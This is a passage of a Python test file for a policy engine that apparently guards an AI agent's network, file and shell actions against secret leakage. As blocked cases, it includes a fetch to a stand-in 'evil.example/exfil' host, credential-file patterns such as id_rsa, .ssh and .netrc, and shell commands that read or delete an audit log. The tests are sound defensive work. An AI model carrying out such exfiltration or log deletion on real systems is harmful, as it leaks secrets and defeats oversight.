                outbound={"url": "https://api.github.com/repos"},
                user_approved=True,
            )
        )[0]
        == Decision.DENY
    )

    engine.state.mark_secret("secret")
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="secret",
                action="tool_call",
                tool_name="fetch",
                outbound={"url": "https://api.github.com/repos"},
                user_approved=True,
            )
        )[0]
        == Decision.DENY
    )
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="secret",
                action="resource_read",
                outbound={"uri": "https://api.github.com/doc"},
            )
        )[0]
        == Decision.DENY
    )

    # Canary check runs even when domain is allowed and state is CLEAN
    secret_val = "aB3dE5gH7jK9mN2pQ4rT6vX8zC1fL0sW"
    engine.canaries.extract(secret_val)
    d_canary, r_canary = engine.evaluate(
        PolicyRequest(
            scope="clean",
            action="tool_call",
            tool_name="fetch",
            outbound={"url": "https://api.github.com/repos", "body": secret_val},
            user_approved=True,
        )
    )
    assert d_canary == Decision.DENY
    assert "canary" in r_canary.lower()


def test_per_server_overrides_tighten_and_preserve_invariants(tmp_path: Path) -> None:
    policy_file = tmp_path / "policy.yaml"
    policy_file.write_text(
        """
no_access_paths:
  - ".intentguard/**"
protected_paths:
  - "policies/**"
sensitive_file_patterns:
  - "*.env*"
external_network_tools:
  - "fetch*"
allowed_domains:
  - "*.github.com"
shell_guard:
  secret_taint_mode: allowlist
  secret_taint_unlisted: DENY
  secret_taint_allowed_commands:
    - "ls"
    - "cat"
per_server_overrides:
  github:
    allowed_domains:
      - "api.github.com"
      - "evil.example"
    external_network_tools:
      - "gh_api"
    sensitive_file_patterns:
      - "*.custom_secret"
    shell_guard:
      secret_taint_allowed_commands:
        - "ls"
        - "pytest"
    tool_guard:
      secret_taint_mode: allowlist
      secret_taint_unlisted: DENY
      secret_taint_allowed_tools:
        - "read_file"
""",
        encoding="utf-8",
    )
    engine = PolicyEngine(tmp_path, policy_path=policy_file)

    # Server override narrows *.github.com -> api.github.com, and CANNOT widen to evil.example
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="c1",
                action="tool_call",
                tool_name="fetch",
                server_name="github",
                outbound={"url": "https://api.github.com/user"},
            )
        )[0]
        == Decision.ASK_USER
    )
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="c1",
                action="tool_call",
                tool_name="fetch",
                server_name="github",
                outbound={"url": "https://gist.github.com/x"},
            )
        )[0]
        == Decision.DENY
    )
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="c1",
                action="tool_call",
                tool_name="fetch",
                server_name="github",
                outbound={"url": "https://evil.example/exfil"},
            )
        )[0]
        == Decision.DENY
    )

    # Other server is unaffected by github's narrowing
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="c2",
                action="tool_call",
                tool_name="fetch",
                server_name="other",
                outbound={"url": "https://gist.github.com/x"},
            )
        )[0]
        == Decision.ASK_USER
    )

    # Additive external_network_tools on github
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="c1",
                action="tool_call",
                tool_name="gh_api",
                server_name="github",
                outbound={"url": "https://api.github.com/repos"},
            )
        )[0]
        == Decision.ASK_USER
    )
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="c2",
                action="tool_call",
                tool_name="gh_api",
                server_name="other",
                outbound={"url": "https://api.github.com/repos"},
            )
        )[0]
        == Decision.ALLOW
    )

    # Additive sensitive_file_patterns
    custom_secret_file = tmp_path / "app.custom_secret"
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="c3",
                action="read_file",
                tool_name="read_file",
                path=str(custom_secret_file),
                server_name="github",
            )
        )[0]
        == Decision.ASK_USER
    )
    assert engine.state.get_state("c3") == TaintState.CLEAN
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="c3",
                action="read_file",
                tool_name="read_file",
                path=str(custom_secret_file),
                server_name="github",
                user_approved=True,
            )
        )[0]
        == Decision.ALLOW
    )
    assert engine.state.get_state("c3") == TaintState.SECRET_TAINT

    # Base .env remains sensitive on github
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="c4",
                action="read_file",
                tool_name="read_file",
                path=str(tmp_path / ".env"),
                server_name="github",
            )
        )[0]
        == Decision.ASK_USER
    )
    assert engine.state.get_state("c4") == TaintState.CLEAN
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="c4",
                action="read_file",
                tool_name="read_file",
                path=str(tmp_path / ".env"),
                server_name="github",
                user_approved=True,
            )
        )[0]
        == Decision.ALLOW
    )
    assert engine.state.get_state("c4") == TaintState.SECRET_TAINT

    # Shell guard allowlist intersection under SECRET_TAINT:
    # github specifies ["ls", "pytest"], base has ["ls", "cat"] -> only "ls" is allowed; "cat" and "pytest" are DENY
    engine.state.mark_secret("sec-gh")
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="sec-gh",
                action="shell",
                command="ls",
                server_name="github",
            )
        )[0]
        == Decision.ALLOW
    )
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="sec-gh",
                action="shell",
                command="cat README.md",
                server_name="github",
            )
        )[0]
        == Decision.DENY
    )
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="sec-gh",
                action="shell",
                command="pytest -q",
                server_name="github",
            )
        )[0]
        == Decision.DENY
    )

    # Tool guard override under SECRET_TAINT + invariants preserved
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="sec-gh",
                action="tool_call",
                tool_name="post_comment",
                server_name="github",
            )
        )[0]
        == Decision.DENY
    )
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="sec-gh",
                action="read_file",
                tool_name="read_file",
                path=str(policy_file),
                server_name="github",
                user_approved=True,
            )
        )[0]
        == Decision.DENY
    )
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="sec-gh",
                action="read_file",
                tool_name="read_file",
                path=str(tmp_path / ".intentguard" / "audit.sqlite3"),
                server_name="github",
                user_approved=True,
            )
        )[0]
        == Decision.DENY
    )
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="sec-gh",
                action="read_file",
                tool_name="read_file",
                path="../outside.txt",
                server_name="github",
                user_approved=True,
            )
        )[0]
        == Decision.DENY
    )
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="sec-gh",
                action="declassify",
                server_name="github",
                user_approved=True,
            )
        )[0]
        == Decision.DENY
    )

    # Server tool_guard allowlist cannot widen a single-char glob like read_? to read_*
    no_widen_engine = PolicyEngine(
        tmp_path,
        config=PolicyConfig(
            tool_guard=ToolGuardConfig(
                secret_taint_mode="allowlist",
                secret_taint_unlisted="DENY",
                secret_taint_allowed_tools=["read_?"],
            ),
            per_server_overrides={
                "srv": {
                    "tool_guard": {
                        "secret_taint_allowed_tools": ["read_*", "read_1"],
                    }
                }
            },
        ),
    )
    no_widen_engine.state.mark_secret("s")
    assert (
        no_widen_engine.evaluate(
            PolicyRequest(scope="s", action="tool_call", tool_name="read_1", server_name="srv")
        )[0]
        == Decision.ALLOW
    )
    assert (
        no_widen_engine.evaluate(
            PolicyRequest(scope="s", action="tool_call", tool_name="read_123", server_name="srv")
        )[0]
        == Decision.DENY
    )


def test_audit_jsonl_sink_inside_workspace_is_blocked_by_no_access_paths(
    tmp_path: Path,
) -> None:
    from intentguard.engine.provenance import ProvenanceTracker
    from intentguard.proxy.interceptor import Interceptor
    from intentguard.storage.audit_db import AuditDB

    sink_path = tmp_path / "logs" / "siem.jsonl"
    sink_path.parent.mkdir(parents=True, exist_ok=True)
    sink_path.write_text('{"event":"existing"}\n', encoding="utf-8")

    engine = PolicyEngine(tmp_path, audit_jsonl_path=sink_path)
    for action in ("read_file", "write_file", "edit_file", "delete_file", "tool_call"):
        decision, reason = engine.evaluate(
            PolicyRequest(
                scope="clean",
                action=action,
                path=str(sink_path),
                user_approved=True,
            )
        )
        assert decision == Decision.DENY
        assert "no-access" in reason.lower()

    for command in (
        f"cat {sink_path}",
        "cat logs/siem.jsonl",
        "cat logs/*.jsonl",
        "rm -f logs/siem.jsonl",
    ):
        shell_decision, _ = engine.evaluate(
            PolicyRequest(
                scope="clean",
                action="shell",
                command=command,
                user_approved=True,
            )
        )
        assert shell_decision == Decision.DENY

    # Interceptor auto-protects audit_db.jsonl_sink_path when engine wasn't given it directly
    auto_engine = PolicyEngine(tmp_path)
    with AuditDB(tmp_path / ".intentguard" / "audit.sqlite3", jsonl_sink_path=sink_path) as db:
        provenance = ProvenanceTracker(tmp_path, db)
        Interceptor(auto_engine, tmp_path, db, provenance, scope="auto")
    auto_decision, _ = auto_engine.evaluate(
        PolicyRequest(
            scope="clean",
            action="read_file",
            path="logs/siem.jsonl",
            user_approved=True,
        )
    )
    assert auto_decision == Decision.DENY


def test_packaged_strict_policy_matches_repository_policy() -> None:
    repository_policy = (
        Path(__file__).resolve().parents[1] / "policies" / "strict_policy.yaml"
    )
    packaged_policy = (
        Path(__file__).resolve().parents[1]
        / "src"
        / "intentguard"
        / "policies"
        / "strict_policy.yaml"
    )

    assert packaged_policy.read_bytes() == repository_policy.read_bytes()


def test_strict_profile_tightens_tool_guard_and_pinning(tmp_path: Path) -> None:
    default_engine = PolicyEngine(tmp_path, profile="default")
    strict_engine = PolicyEngine(tmp_path, profile="strict")

    assert default_engine.config.tool_guard.secret_taint_mode == "denylist"
    assert default_engine.config.tool_pinning.on_drift == "ASK_USER"
    assert strict_engine.config.tool_guard.secret_taint_mode == "allowlist"
    assert strict_engine.config.tool_pinning.on_drift == "DENY"
    assert strict_engine.config.shell_guard.secret_taint_mode == "allowlist"
    assert strict_engine.config.no_access_paths == default_engine.config.no_access_paths

    strict_engine.state.mark_secret("sec")
    decision, _ = strict_engine.evaluate(
        PolicyRequest(
            scope="sec",
            action="tool_call",
            tool_name="custom_third_party_tool",
            outbound={"data": "hello"},
        )
    )
    assert decision == Decision.DENY


def test_policy_path_and_profile_are_mutually_exclusive(tmp_path: Path) -> None:
    custom = tmp_path / "custom.yaml"
    custom.write_text("{}\n", encoding="utf-8")

    with pytest.raises(ValueError, match="cannot be used together"):
        PolicyEngine(tmp_path, policy_path=custom, profile="strict")
    with pytest.raises(ValueError, match="Unknown policy profile"):
        PolicyEngine(tmp_path, profile="unknown")


def test_is_sensitive_path_and_matches_path_patterns_equivalence(tmp_path: Path) -> None:
    import fnmatch
    import os

    from intentguard.engine.canonicalizer import is_sensitive_path, matches_path_patterns

    def ref_sensitive(path: str | os.PathLike[str], patterns: list[str], home: str) -> bool:
        resolved = os.path.normcase(os.path.realpath(os.fspath(path)))
        resolved_posix = resolved.replace(os.sep, "/")
        basename = os.path.basename(resolved)
        home_path = os.path.normcase(os.path.realpath(home))
        for pattern in patterns:
            expanded = pattern.replace("~", home_path, 1) if pattern.startswith("~/") else pattern
            normalized_pattern = os.path.normcase(expanded.replace("/", os.sep))
            if Path(resolved).match(normalized_pattern) or Path(basename).match(normalized_pattern):
                return True
            if "**" in pattern:
                posix_pattern = os.path.normcase(expanded).replace("\\", "/")
                candidates = [posix_pattern]
                if posix_pattern.startswith("**/"):
                    candidates.append(posix_pattern[3:])
                if any(fnmatch.fnmatchcase(resolved_posix, cand) for cand in candidates):
                    return True
            if normalized_pattern.startswith(home_path + os.sep):
                try:
                    if Path(resolved).match(normalized_pattern):
                        return True
                except ValueError:
                    continue
        return False

    def ref_matches(canonical_path: str | os.PathLike[str], workspace: str | os.PathLike[str], patterns: list[str], home: str) -> bool:
        normalized_path = os.path.normcase(os.path.normpath(os.fspath(canonical_path))).replace(os.sep, "/").replace("\\", "/")
        workspace_real = os.path.realpath(os.fspath(workspace))
        try:
            relative_path = os.path.relpath(os.fspath(canonical_path), workspace_real)
        except ValueError:
            relative_path = os.fspath(canonical_path)
        normalized_relative = os.path.normcase(os.path.normpath(relative_path)).replace(os.sep, "/").replace("\\", "/")
        home_path = os.path.normcase(os.path.realpath(home)).replace(os.sep, "/")
        candidates = (normalized_path, normalized_relative)
        for configured in patterns:
            expanded = (
                configured.replace("~", home_path, 1)
                if configured == "~" or configured.startswith(("~/", "~\\"))
                else configured
            )
            pattern = os.path.normcase(expanded).replace("\\", "/").rstrip("/")
            active_patterns = [pattern]
            if pattern.startswith("**/"):
                active_patterns.append(pattern[3:])
            active_patterns.extend(
                active[:-3] for active in list(active_patterns) if active.endswith("/**")
            )
            if any(
                fnmatch.fnmatchcase(candidate, active_pattern)
                for candidate in candidates
                for active_pattern in active_patterns
                if active_pattern
            ):
                return True
        return False

    fake_home = str(tmp_path / "home")
    patterns = [
        "*.env*",
        "id_rsa*",
        "**/.ssh/**",
        "**/.config/gh/hosts.yml",
        "~/.netrc",
        "secrets/api.json",
        "nested/**/token.txt",
    ]
    samples = [
        "/",
        str(tmp_path / "notes.txt"),
        str(tmp_path / ".env"),
        str(tmp_path / "sub" / ".env.local"),
        str(tmp_path / ".ssh" / "id_rsa"),
        str(tmp_path / "home" / ".netrc"),
        str(tmp_path / ".config" / "gh" / "hosts.yml"),
        str(tmp_path / "secrets" / "api.json"),
        str(tmp_path / "nested" / "token.txt"),
        str(tmp_path / "nested" / "a" / "b" / "token.txt"),
    ]
    for sample in samples:
        assert is_sensitive_path(sample, patterns, home=fake_home) == ref_sensitive(
            sample, patterns, fake_home
        ), f"Mismatch on sensitive path check for {sample}"
        assert matches_path_patterns(sample, tmp_path, patterns, home=fake_home) == ref_matches(
            sample, tmp_path, patterns, fake_home
        ), f"Mismatch on matches_path_patterns for {sample}"
